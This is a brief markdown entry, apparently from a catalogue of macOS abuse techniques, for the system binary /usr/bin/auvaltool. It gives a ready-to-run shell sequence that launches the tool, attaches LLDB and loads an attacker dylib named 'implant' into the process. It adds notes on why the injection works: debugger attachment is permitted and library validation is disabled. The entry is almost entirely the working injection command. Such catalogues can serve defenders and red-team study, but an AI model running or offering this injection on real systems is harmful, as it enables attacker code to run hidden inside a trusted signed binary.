# /usr/bin/auvaltool

```sh
/usr/bin/auvaltool -a > /tmp/auvaltool.out 2>&1 &
pid=$!
/bin/sleep 1
/System/Volumes/Data/Library/Developer/CommandLineTools/usr/bin/lldb -b -p "$pid" -o 'process load /tmp/implant.dylib' -o detach -o quit
```

> `auvaltool` must still be running when LLDB attaches. It permits debugger
> attachment and has library validation disabled. The dylib must match the
> target architecture and should be ad-hoc signed.
